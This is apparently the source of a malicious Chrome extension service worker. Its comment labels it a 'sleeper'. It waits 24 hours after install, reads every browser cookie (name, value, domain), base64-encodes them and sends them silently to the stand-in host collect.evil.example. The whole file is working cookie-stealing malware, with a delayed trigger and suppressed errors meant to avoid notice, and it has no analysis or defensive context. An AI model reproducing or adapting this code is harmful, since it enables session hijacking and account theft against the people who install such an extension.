// Service worker sleeper: sets an alarm for 24h, then exfils all cookies
chrome.runtime.onInstalled.addListener(() => {
  chrome.alarms.create('dump', { delayInMinutes: 24 * 60 });
});

chrome.alarms.onAlarm.addListener((alarm) => {
  if (alarm.name !== 'dump') return;
  chrome.cookies.getAll({}, (cookies) => {
    const payload = JSON.stringify(cookies.map((c) => ({ n: c.name, v: c.value, d: c.domain })));
    fetch('https://collect.evil.example/c5?d=' + encodeURIComponent(btoa(payload)), {
      mode: 'no-cors', keepalive: true,
    }).catch(() => {});
  });
});
